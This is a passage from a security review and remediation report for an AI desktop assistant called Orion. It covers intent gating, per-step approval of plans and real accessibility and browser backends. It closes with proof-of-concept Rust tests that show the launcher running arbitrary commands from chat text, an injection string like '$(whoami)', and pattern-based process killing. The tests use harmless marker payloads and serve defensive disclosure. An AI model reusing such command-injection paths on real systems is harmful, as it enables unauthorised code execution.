  "open the file manager" -> Refusal { reason: "I don't know a folder called
                                 'file manager'. Orion can open: Desktop,
                                 Documents, Downloads, Home, Music, Pictures,
                                 Videos." }
```

But whether "file manager" is an application or a folder is not a matter
of opinion. It is a fact about Orion's allowlist, and Orion already knows
it: *file manager* is an alias of the file-explorer application, and
*downloads* is a known folder. So the mapping layer now corrects the
kind when the target is real but is the other kind of thing
(`intent/capability.rs`, `correct_target`):

```text
  launch_app + "downloads"      -> open_folder  ("downloads" is a folder)
  open_folder + "file manager"  -> launch_app   ("file manager" is an application)
```

The correction is recorded in the reason, so the audit trail says what
happened and why.

**This is not the keyword matcher coming back.** That one chose *whether
to act* from the words in the sentence. This one runs after the model has
already decided to act and has named a target, and it can only move a
request between two allowlisted things: an application on the list, or a
known folder. It cannot introduce an application and it cannot produce a
path.

#### The gate's ranking is not passed to the model

An earlier version passed the gate's ranked capabilities to the model as a
hint. It made the model **worse**. The ranking has nine capabilities in
it, so as a hint it says nothing, and the model latched onto whichever it
saw last: *open the file manager* came back as `launch_app` when the
model was left to choose, and as `open_folder` when it was shown a list
containing both.

Measured against the real 1.5B model, over twelve commands and six
ordinary statements, with the mapping correction applied:

| Prompt variant | Commands right | Ordinary statements read as conversation |
|---|---|---|
| Ranking in the prompt, with the alias list | 11/12 | 1/6 |
| No ranking, with the alias list | 11/12 | 2/6 |
| **No ranking, no alias list** | **11/12** | **3/6** |

The one command that failed in every variant was *bring notepad to the
front*, where the model invented an action name (`bring_notepad_to_the_
front`). That is what the repair pass is for, and it fixes it: the model
is asked once more, told exactly what was wrong, and answers
`focus_window`.

The ordinary statements are caught by the veto before the model is asked
at all, so the model's score on them is defence in depth rather than the
thing that holds the line. It is in the table because it is the honest
measurement, and because "the prompt makes the model slightly less bad at
statements" is still worth having.

### 11.5 What the model is asked, and what llama-server needs

The intent request is an ordinary `/v1/chat/completions` call with a
`tools` array. Two things about it are easy to get wrong, and both fail
silently — the intent step simply stops working and every message becomes
ordinary conversation:

* **llama-server refuses `tools` unless it was started with `--jinja`.**
  That is a startup flag, so it is now in `loading::chat_server_args`.
* **llama-server rejects `tool_choice` outright.** It is not sent.

Both are pinned by tests in `src-tauri/tests/engine_tool_calling.rs`, which
check the request against a server that answers with a canned reply.

### 11.6 The exit criteria

| # | Criterion | Where it is proved | Result |
|---|---|---|---|
| 3 | The 10 ordinary sentences cause zero actions | `intent/veto.rs` and `intent/decide.rs` (deterministic) and `tests/phase2_intent.rs` (live, real model) | **met** |
| 7 | `10 + 5 * 2` → 20 | `automation/math.rs`, `tests/phase2_intent.rs` (live) | **met** |
| 8 | "explain how a calculator works" reaches the model as a question | `intent/veto.rs`, `tests/phase2_intent.rs` | **met** |

The live test (`src-tauri/tests/phase2_intent.rs`, `ORION_LIVE_MODEL=1`)
runs the real 1.5B model and the real embedding model against:

* the **ten** ordinary sentences — seven from the assessment plus three
  statements — and asserts that every one of them is answered as ordinary
  conversation, not merely that nothing happened;
* **six** commands, each with the capability it has to produce, and
  asserts the capability rather than "something happened". Getting the
  right *kind* of action on the wrong target is still a wrong action, and
  the model once turned *open the file manager* into a refusal;
* the arithmetic.

The last green run: ten ordinary sentences produced zero actions, all six
commands produced the right capability, and `10 + 5 * 2` answered 20.

### 11.7 What was *not* proven

* **The whole sweep against the 3B model.** The build machine for this
  phase has two cores and 2 GB of RAM. Qwen2.5-3B runs at about a quarter
  of a token a second there, so a ten-sentence sweep takes hours. The live
  test uses the 1.5B model, which is fast enough to run and still follows
  the tool schema. The 3B model was exercised, but not across the sweep.
* **A real desktop.** The intent step's decisions were exercised end to
  end; the *effects* were not. There is no display server on the build
  machine, so "open the file manager" was checked for producing a plan,
  not for opening a window.
* **The 3B model's answers to the ten ordinary sentences.** The veto
  catches all ten before the model is asked, so the 3B model is never
  asked about them in the live test. That is the design working, but it
  also means the sweep does not measure what the 3B model *would* have
  said about them.
* **The model's own judgement on statements.** The veto, not the model,
  is what keeps *the weather in Tokyo is nice today* from opening a
  browser. The prompt also asks for `conversation` on statements, and the
  model honours that about half the time. A future model that honoured it
  always would make the veto redundant; that has not been proven, and it
  is not load-bearing.

### 11.8 Per-step approval of a multi-step plan

The product decision is that every step of a multi-step command is
checked **and approved** separately. Pricing a plan as its worst step and
putting the whole workflow to the user in one prompt does not satisfy
that: the steps were checked individually, but they were not *approved*
individually, and a destructive step could hide behind a harmless one.

So a plan is taken apart at the broker (`src-tauri/src/broker/mod.rs`):

* every step is tiered on its own, and a blocked step blocks the whole
  plan;
* the first step is what waits for the user, and the prompt says which
  step it is out of how many;
* the next step is only issued once the previous one has been approved
  **and run** — `broker_confirm_ticket` returns the next step's ticket,
  and the dialog asks about that one;
* declining one step declines the rest of it, and a step that fails stops
  the plan.

A single-step plan is not a multi-step plan, so it is priced the ordinary
way: one action, one verdict.

The backend is `broker::PlanEvaluation` and `broker::ActionOutcome::StepApproved`;
the frontend half is `src/ActionConfirmation.jsx`, which keeps the dialog
open and swaps in the next step.


### Phase 3 — Make Orion actually see

- One interface, two real implementations to begin with (Windows UI Automation, Linux
  AT-SPI). macOS is deferred, and the interface leaves room for it.
- Real positions, real buttons. If a platform can't do it, say so instead of faking it.
- Stable references that error out when stale, instead of clicking `[200, 200]`.
- **The browser becomes a browser.** Today it is an HTTP fetch that scrapes the HTML
  into a fake tree, and the browser panel falls back to a *synthesised page* when the
  real one cannot be fetched. Phase 3 replaces that with a real browser process, so
  "open the browser and search for X" has a browser to open — and the fallback page
  goes away with it.

**Done when:** a real Notepad window gives a real tree; two different desktops give two
different snapshots; an unknown button is an error.

**State: done.** See §12 for what was built and what was measured.

### Phase 4 — Make the actions honest

- No shell commands. Pass arguments as arguments.
- Escape typing properly so `1+1` types as `1+1`.
- Replace fixed waits with real "is it ready yet?" checks.
- Report **done** only when it's actually done; report **failed** otherwise.

**Done when:** typing `1+1` gives `1+1`; typing `$(whoami)` gives those characters;
`pkill -f` is gone; a failed launch says it failed.

### Phase 5 — Make voice trustworthy

- Wake word or push-to-talk (your call — see below).
- Carry confidence and alternatives all the way through.
- Mark voice commands as voice, and apply the voice rules.
- Measure the real delay from "you stop talking" to "it happened".

**Done when:** room noise with the mic open does nothing; an unclear sentence asks
instead of acting; spoken destructive commands always confirm.

### Phase 6 — One place to see everything

- The manual panel and voice use the same pipeline — same confirmation, same history.
- Real confirmation dialogs showing what will happen.
- An action history you can look at, with undo where possible.

**Done when:** a voice command and a typed command produce identical records apart from
the source.

### Order

```
Phase 0  Close the holes           ← critical, do this first
Phase 1  Plug in safety            ← needs to exist before voice rules
Phase 2  Understand commands
Phase 3  See the screen     ─┐
Phase 4  Honest actions    ─┴─ can run in parallel
Phase 5  Trustworthy voice        ← needs Phase 1
Phase 6  One place to see it all
```

---

---

## 12. Phase 3 — Make Orion actually see

### 12.1 What was wrong

Phase 3 had two halves, and both halves were fabrication.

**The desktop.** The driver had a Windows branch that did not read the
accessibility tree at all. It listed processes with a PowerShell script,
gave every window the rectangle `[100 + i * 30, 100 + i * 30, 900, 600]`,
and then invented the controls inside it — every Notepad got an
`Edit / Document Text Area`, every Calculator got a
`Text / Calculator Display`. On every other platform it returned a
hardcoded three-window tree: Notepad, Calculator, File Explorer, at
fixed positions.

Two consequences, both of them serious:

* two different desktops produced **byte-identical** snapshots, so
  nothing could tell them apart; and
* an element reference that was not in the snapshot was clicked at
  `[200, 200]` — a fixed point in the top-left of the screen. "Click the
  thing I meant" became "click whatever was at that point".

**The browser.** The "browser" was an HTTP fetch. Orion downloaded the
page's HTML and looked for `<a>`, `<button>` and `<input>` in it. That
meant it never ran the page, so it never saw the page a person sees;
it could not act on anything, because there was no page to act on; and
when it found fewer than three recognisable tags it **invented** a
node — a "content" element built from the first 1,500 characters of an
`<article>` or `<main>` element, and a description lifted out of a
`<meta>` tag — and presented that to the model as the page.

### 12.2 The interface

There is now one interface, `automation::accessibility::Accessibility`,
with one real implementation per platform:

```rust
pub trait Accessibility: Send + Sync {
    fn snapshot(&self) -> BoxFuture<'_, Result<Tree>>;
    fn act<'a>(&'a self, reference: &'a ElementRef, action: ElementAction)
        -> BoxFuture<'a, Result<String>>;
}
```

`Tree` is Orion's own element shape, so the formatting, the interactive
list and the prompt text are written once and are the same on every
platform. `ElementAction` is `Click`, `Focus`, `SetText` and
`ReadText`.

macOS is deferred, and the interface leaves room for it: the one thing
that is missing is a backend, not a place to put one. Until there is
one, the honest answer is an error saying Orion cannot see that desktop
yet.

### 12.3 What a reference is, and why it is not an index

This is the part that needed measuring rather than reasoning.

**An index is not an identity.** Measured against the real accessibility
bus, asking for a child at index 9999 does *not* fail: it returns a
plausible proxy that resolves to a real object. A reference built from
indices would therefore have quietly become a click on the wrong
control the moment the tree shifted — and the tree shifts whenever a
window opens.

**A platform handle is an identity, but building one proves nothing.**
On Linux the element's identity is its AT-SPI object reference — the
application's bus name and the object's path. On Windows it is the UI
Automation runtime id. Both are stable for as long as the element
exists.

But building a D-Bus proxy for a reference is *lazy*. A reference to a
path that does not exist builds without complaint; so does one naming a
bus that does not exist. The proxy has to be **used** before it means
anything.

So a reference carries the platform's handle *and* a signature — the
role and the name the element had when the reference was handed out —
and resolution ends in a use: the element's role and name are read back
and compared. A reference to an element that is gone, or to one that is
now something else, is an error.

There is no coordinate fallback anywhere in the module.

### 12.4 Linux: AT-SPI2, in pure Rust

The `atspi` crate speaks AT-SPI2 directly, over `zbus`. It was chosen
over the C bindings (`libatspi` + `gobject`) for three reasons: the
binary grows no new native dependency, the build needs no C toolchain
or sysroot, and it does not require the AT-SPI library version on the
user's machine to match the one it was built against — which is the
usual way a D-Bus accessibility client breaks on a real Linux desktop.

The tree is walked **iteratively**. A recursive walk over an
accessibility tree needs boxing to compile inside an async function; a
work queue needs neither, and it cannot overflow the stack on a
pathological tree.

### 12.5 Windows: UI Automation

The Windows branch reads the real tree through `IUIAutomation`:
`CurrentControlType`, `CurrentName`, `CurrentClassName`,
`CurrentBoundingRectangle`, `CurrentIsEnabled`,
`CurrentHasKeyboardFocus`, and the element's runtime id.

Two things about it are worth recording.

**It is type-checked, not just written.** The whole Orion crate cannot
be cross-checked for Windows here — `rusqlite` compiles SQLite from C
and there is no Windows C toolchain — so the backend is checked through
a harness that carries the same module with the same module paths:

```
scripts/check-windows-backend.sh
```

**The COM apartment is entered and left per call.** COM objects are
apartment-bound, so the whole Windows action is written as one
*synchronous* function (`act_now`) and the async wrapper just calls it.
That way the COM pointers never have to be `Send`, which they are not
and must not be.

### 12.6 The browser becomes a browser

`browser::cdp` is a Chrome DevTools Protocol client, and
`browser::driver` starts a real Chromium or Edge process:

* `--remote-debugging-port=0`, and the port the browser chose is read
  out of `DevToolsActivePort` in the profile directory — guessing a
  port and hoping it is free is how a second Orion breaks the first;
* `--user-data-dir` pointing at Orion's own directory, so the user's
  cookies, passwords and history are never opened;
* `Page.navigate`, then `Accessibility.getFullAXTree`, which is the
  tree a screen reader would read;
* actions are real: `DOM.getBoxModel` for the position, then
  `Input.dispatchMouseEvent` to press, and `DOM.focus` plus
  `Input.insertText` to type.

Two new capabilities came with it — `BrowserClick` and `BrowserType` —
because a browser you can only read is still not a browser. They are
tiered `T2Destructive` and they confirm like every other destructive
step.

The HTTP scraper, the tag-matching parser and the synthesised-page
fallback are gone.

### 12.7 The application layer

The platform could be seen and acted on, but the *application* did not
use it yet. There was no `browser_click` command at all; the browser
panel opened on a page of canned Yahoo Finance text with a made-up
share price on it; and the desktop panel listed window titles but could
not press anything it listed.

Four things changed.

**The commands exist.** `browser_click` and `browser_type` are Tauri
commands now, priced by the broker and confirmed like every other
destructive step. `desktop_click` takes an element reference, and the
panel passes one — with no coordinates at all.

**The command list is reachable from outside the binary.** It used to
live inline in `run()`, where nothing but the binary could see it, so
the tests exercised the managers directly and a command that was never
registered could not be caught. It is now `app_invoke_handler()`, and it
is generic over the runtime — which meant the commands that take an
application handle had to become generic too, because a handler built
for Wry cannot be built for the mock runtime the tests use.

**The panels show only what was observed.** The browser panel starts
empty and says so; it fills in when the backend reports a real page.
The desktop panel lists the controls the accessibility tree named, and
presses them by reference.

**The user is never shown an internal handle.** A reference such as
`e12` or `@d3` is Orion's own. The confirmation prompt names the
element by its accessible label, and the browser panel strips the
reference markers out of the page text it renders.

The evidence is `scripts/verify-phase3-app.sh`: it drives the real
command list — through Tauri's own IPC, the broker, the confirmation
ticket and the executor — against a real Chromium and a real desktop,
and then starts the real application binary and checks that it loads
the real frontend.

### 12.8 What was measured

The evidence is in `docs/PHASE-3-VERIFICATION.md`. The short version:

* `scripts/verify-phase3.sh` starts **two entirely separate desktops**
  — two X servers, two D-Bus sessions, two accessibility buses — and
  runs the live test against each. The two snapshots differ.
* `scripts/verify-phase3-browser.sh` drives a real Chromium over the
  DevTools Protocol, presses a button by reference, and checks that
  the page's own JavaScript ran. A scraper cannot pass that.
* `scripts/check-windows-backend.sh` compiles the Windows backend for
  `x86_64-pc-windows-msvc`.
* `scripts/verify-phase3-app.sh` drives the *application* — the real
  command list, through Tauri's own IPC — against a real Chromium and a
  real desktop, and then starts the real application binary against the
  real frontend.

### 12.9 What was *not* proven

* **Windows was not run.** There is no Windows machine here. The
  backend type-checks for the Windows target and is written against the
  documented UIA API, but no UIA call has been executed.
* **macOS was not started.** The interface leaves room for it; the
  backend does not exist.
* **The browser was driven on a local page**, not on the open web.

---

---

## Appendix A — the proof

Eight test programs, written against Orion's real code and run with
`cargo test --locked --lib`. **All 8 reproduced the bug they targeted.** They were
removed after the run; the code is below so you can re-run any of them.

Add to `src-tauri/src/automation/mod.rs`:

```rust
#[cfg(test)]
mod poc_tests {
    use super::*;
    use std::path::PathBuf;

    fn tmp_marker(name: &str) -> PathBuf {
        std::env::temp_dir().join(format!("orion-poc-{name}"))
    }

    /// TEST 1: "open <app>" runs an arbitrary program.
    #[tokio::test]
    async fn poc_1_launch_app_runs_an_arbitrary_program() {
        let marker = tmp_marker("poc1-exec");
        let _ = std::fs::remove_file(&marker);
        let mgr = OsAutomationManager::new();
        let _ = mgr.launch_app(&format!("touch {}", marker.display())).await;
        tokio::time::sleep(std::time::Duration::from_millis(800)).await;
        assert!(marker.exists(), "TEST 1 FAILED: arbitrary program did not execute");
        let _ = std::fs::remove_file(&marker);
    }

    /// TEST 2: same thing, reached the way a user reaches it — normal chat.
    #[tokio::test]
    async fn poc_2_autonomous_hook_launches_arbitrary_program_from_a_sentence() {
        let marker = tmp_marker("poc2-exec");
        let _ = std::fs::remove_file(&marker);
        let mgr = OsAutomationManager::new();
        let res = detect_and_execute_desktop_action(&format!("open touch {}", marker.display()), &mgr).await;
        tokio::time::sleep(std::time::Duration::from_millis(800)).await;
        assert!(marker.exists(), "TEST 2 FAILED: the autonomous path did not execute the payload");
        assert!(res.is_some(), "TEST 2 FAILED: the hook did not fire");
        let _ = std::fs::remove_file(&marker);
    }

    /// TEST 3: the detector fires on ordinary sentences.
    #[tokio::test]
    async fn poc_3_detector_fires_on_conversational_mentions() {
        let mgr = OsAutomationManager::new();
        let cases = [
            ("explain how a calculator works", true),
            ("the calc function in my code is wrong", true),
            ("show me the documents", true),
            ("what is a file manager used for", false),
            ("tell me about the terminal in Linux", false),
            ("open the file manager", true),
            ("write down the meeting notes", true),
            ("can you explain what a file explorer does", false),
            ("summarize the downloads folder contents", false),
            ("open downloads", true),
        ];
        let mut fired = Vec::new();
        let mut mismatch = Vec::new();
        for (phrase, expected) in cases {
            let r = detect_and_execute_desktop_action(phrase, &mgr).await;
            let did = r.is_some();
            if did { fired.push(phrase); }
            if did != expected { mismatch.push(format!("{phrase:?} fired={did} expected={expected}")); }
        }
        println!("TEST 3 fired on: {fired:?}");
        println!("TEST 3 mismatches: {mismatch:?}");
        assert!(fired.len() >= 5, "TEST 3: expected at least 5 false positives, got {fired:?}");
    }

    /// TEST 4: the only guard is a 35-character cap.
    #[tokio::test]
    async fn poc_4_the_only_guard_is_a_length_cap() {
        let mgr = OsAutomationManager::new();
        let payload = "touch /tmp/orion-poc-cap-check".to_string();
        assert!(payload.len() < 35, "payload must fit under the cap");
        let marker = tmp_marker("cap-check");
        let _ = std::fs::remove_file(&marker);
        let r = detect_and_execute_desktop_action(&format!("open touch {}", marker.display()), &mgr).await;
        tokio::time::sleep(std::time::Duration::from_millis(800)).await;
        assert!(r.is_some(), "TEST 4 FAILED: action did not fire");
        assert!(marker.exists(), "TEST 4 FAILED: payload under the length cap did not execute");
        let _ = std::fs::remove_file(&marker);
    }

    /// TEST 5: an unknown button silently clicks [200, 200].
    #[tokio::test]
    async fn poc_5_unknown_element_ref_falls_back_to_a_fixed_coordinate() {
        let mgr = OsAutomationManager::new();
        let _ = mgr.snapshot().await;
        let res = mgr.click("@d99", None, None, None).await
            .expect("click must not fail on an unknown ref");
        assert!(res.contains("200, 200"), "TEST 5: expected the [200,200] fallback, got: {res}");
    }

    /// TEST 6: Linux close is a full-command-line pattern kill.
    #[tokio::test]
    async fn poc_6_close_window_uses_a_full_command_line_pattern_kill() {
        let mgr = OsAutomationManager::new();
        let marker = tmp_marker("poc6-victim");
        let _ = std::fs::remove_file(&marker);
        let _ = std::process::Command::new("sh")
            .arg("-c").arg(format!("sleep 30 # {}", marker.display())).spawn();
        tokio::time::sleep(std::time::Duration::from_millis(300)).await;
        let _ = mgr.close_window("orion-poc-poc6-victim").await;
        tokio::time::sleep(std::time::Duration::from_millis(500)).await;
        let survivors = std::process::Command::new("pgrep").args(["-f", "orion-poc-poc6-victim"]).output();
        let still_alive = survivors
            .map(|o| String::from_utf8_lossy(&o.stdout).trim().split_whitespace().count())
            .unwrap_or(0);
        assert_eq!(still_alive, 0, "TEST 6: pkill -f did not kill the pattern-matched process");
    }

    /// TEST 7: arithmetic ignores operator order.
    #[test]
    fn poc_7_math_evaluator_ignores_operator_precedence() {
        let cases = [("10 + 5 * 2", 20.0), ("2 * 3 + 4", 10.0), ("100 - 20 - 5", 75.0)];
        let mut wrong = Vec::new();
        for (expr, expected) in cases {
            match evaluate_simple_math(expr) {
                Some((value, formula, _)) if (value - expected).abs() > f64::EPSILON =>
                    wrong.push(format!("{expr}: expected {expected}, got {value} (reported as '{formula}')")),
                None => wrong.push(format!("{expr}: expected {expected}, got None")),
                _ => {}
            }
        }
        println!("TEST 7 wrong: {wrong:?}");
        assert!(wrong.len() == 3, "TEST 7: expected all three to be wrong, got {wrong:?}");
    }

    /// TEST 8: a pure question is hijacked into a desktop action.
    #[tokio::test]
    async fn poc_8_a_pure_question_is_hijacked_into_a_desktop_action() {
        let mgr = OsAutomationManager::new();
        let question = "explain how a calculator works";
        let res = detect_and_execute_desktop_action(question, &mgr).await
            .expect("the detector must capture this question");
        assert_eq!(res.action_type, "calculator");
        assert!(res.direct_answer.contains("Calculator"), "direct answer is the hardcoded string");
        println!("TEST 8 hijacked answer for {:?}: {}", question, res.direct_answer);
    }
}
```

**What came back**

```
running 6 tests
test automation::poc_tests::poc_1_launch_app_runs_an_arbitrary_program ... ok
test automation::poc_tests::poc_2_autonomous_hook_launches_arbitrary_program_from_a_sentence ... ok
test automation::poc_tests::poc_3_detector_fires_on_conversational_mentions ... ok
test automation::poc_tests::poc_4_the_only_guard_is_a_length_cap ... ok
test automation::poc_tests::poc_5_unknown_element_ref_falls_back_to_a_fixed_coordinate ... ok
test automation::poc_tests::poc_6_close_window_uses_a_full_command_line_pattern_kill ... ok

TEST 3 fired on: ["explain how a calculator works", "the calc function in my code is wrong",
                 "show me the documents", "open the file manager", "write down the meeting notes",
                 "open downloads"]
TEST 3 mismatches: []

running 2 tests
TEST 7 wrong: ["10 + 5 * 2: expected 20, got 10 (reported as '5 * 2 = 10')",
               "2 * 3 + 4: expected 10, got 6 (reported as '2 * 3 = 6')",
               "100 - 20 - 5: expected 75, got 80 (reported as '100 - 20 = 80')"]
test automation::poc_tests2::poc_7_math_evaluator_ignores_operator_precedence ... ok
test automation::poc_tests2::poc_8_a_pure_question_is_hijacked_into_a_desktop_action ... ok

TEST 8 hijacked answer for "explain how a calculator works":
    I have opened **Calculator** on your screen ready for your calculations.

test result: ok. 8 passed; 0 failed
```

---

## Appendix B — where each claim comes from

Every claim above traces to a line of Orion's code or to a test above.

| Claim | Where |
|---|---|
| The permission system's `evaluate` is never called | `grep -rn "\.evaluate(\|broker\." src-tauri/src/ --include=*.rs` outside `broker/` — 5 hits, all read-only or admin |
| Confirming a ticket runs nothing | `src-tauri/src/lib.rs:2707-2712` — returns `action.target_summary()` |
| `desktop_execute_plan` is unguarded | Scan of every `async fn desktop_*` body for `require_action_opt_in`; only this one lacks it |
| `browser_snapshot` is unguarded and makes a request | `lib.rs:1819` → `browser/mod.rs:78` → `driver.rs:141` → `driver.rs:110` |
| "Focus window" and "close window" have no permission level | All 22 `ActionKind` variants in `broker/tier.rs:64-122` — only 5 are desktop |
| The detector fires on bare nouns | `automation/mod.rs:291-302` — branch 1 needs no verb |
| Only a 35-character cap guards the launcher | `automation/mod.rs:436-443` |
| Linux runs arbitrary programs | `automation/driver.rs:143-152` — **tests 1, 2, 4** |
| Linux closes by text match | `automation/driver.rs:224-226` — `pkill -f` — **test 6** |
| Mac/Linux use `xdotool` | `automation/driver.rs` — 188, 224, 262, 305, 355 |
| `xdotool` isn't a dependency | `grep -rn "xdotool" scripts/ docs/` — zero hits; `which xdotool` → not installed |
| Errors from those calls are discarded | `let _ = Command::new("xdotool")….output();` at all five sites |
| Window positions are made up | `automation/driver.rs:411` — `rect: [100 + (idx as i32 * 30), …]` |
| Mac/Linux snapshot is a hardcoded literal | `automation/driver.rs:502-590` |
| Active window is guessed from list order | `automation/driver.rs:409` — `is_active: idx == 0` |
| Unknown button clicks `[200, 200]` | `automation/mod.rs:86` — **test 5** |
| No confidence in the transcript | `voice/transcribe.rs:62-68` — `Transcript { text, elapsed_ms }` |
| The browser's confidence is thrown away | `src/VoiceButton.jsx:178-181` — only `transcript` is read |
| Voice and typing meet at one place | `src/App.jsx:1347` (`sendMessage`), `src/App.jsx:1494` (`onTranscript` → `sendMessage(clean, true)`) |
| The voice flag only affects speech-out | `src/App.jsx:1356` (`lastSourceRef`), `src/App.jsx:1215` (only read) |
| Noise detection is the trigger | `voice/listener.rs:146-157` — `Waiting` + speech → `BeginCapture` |
| The browser feature launches nothing | `grep -rn "Command::new\|spawn(" src-tauri/src/browser/` — one `which` probe at `driver.rs:50` |
| No domain allowlist in the browser | `grep -rni "allowlist\|allowed_domain" src-tauri/src/browser/` — zero hits |
| The gate list is hand-written and drifted | `scripts/test-suite.mjs:859-875` — `desktop_execute_plan` missing |
| Only pure functions are tested | `grep -c "#\[test\]\|#\[tokio::test\]" src-tauri/src/automation/*.rs` → `ax.rs` 1, `driver.rs` **0**, `mod.rs` 7 |

---

*No production code was changed to produce this document. The tree matches `45b6ce8`
apart from the documentation corrections listed in the commit message.*
